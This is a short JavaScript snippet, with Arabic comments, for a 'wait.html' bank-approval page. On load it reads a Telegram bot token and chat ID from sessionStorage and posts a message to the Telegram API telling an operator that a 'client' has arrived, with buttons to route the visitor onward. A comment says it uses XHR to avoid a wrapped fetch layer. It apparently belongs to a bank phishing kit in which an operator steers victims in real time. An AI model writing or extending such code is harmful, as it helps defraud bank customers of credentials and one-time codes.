/**
 * wait.html — بعد وصول العميل: رسالة تيليجرام جديدة + أزرار التوجيه
 * يستخدم XHR حتى لا يمر عبر طبقة fetch الملفوفة.
 */
(function () {
  function sendArrivalNotice() {
    if (window.__tgArrivalNotifySent) return;
    var token, chatId, markupStr, markup;
    try {
      token = sessionStorage.getItem('tg_cap_token');
      chatId = sessionStorage.getItem('tg_cap_chat_id');
      markupStr = sessionStorage.getItem('tg_cap_reply_markup');
    } catch (e) {
      return;
    }
    if (!token || chatId === null || chatId === '') return;

    try {
      markup = markupStr ? JSON.parse(markupStr) : null;
    } catch (e2) {
      markup = null;
    }

    var body = {
      chat_id: chatId,
      text:
        'تم التوجيه إلى: wait.html (موافقة البنك)\n\n' +
        '— رسالة جديدة — يمكنك المتابعة عبر الأزرار أدناه.'
    };

    if (markup && markup.inline_keyboard && markup.inline_keyboard.length) {
      body.reply_markup = markup;
    }

    window.__tgArrivalNotifySent = true;

    var xhr = new XMLHttpRequest();
    xhr.open('POST', 'https://api.telegram.org/bot' + token + '/sendMessage', true);
    xhr.setRequestHeader('Content-Type', 'application/json');
    xhr.onerror = function () {
      window.__tgArrivalNotifySent = false;
    };
    xhr.send(JSON.stringify(body));
  }

  function run() {
    setTimeout(sendArrivalNotice, 700);
  }

  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', run);
  } else {
    run();
  }
})();
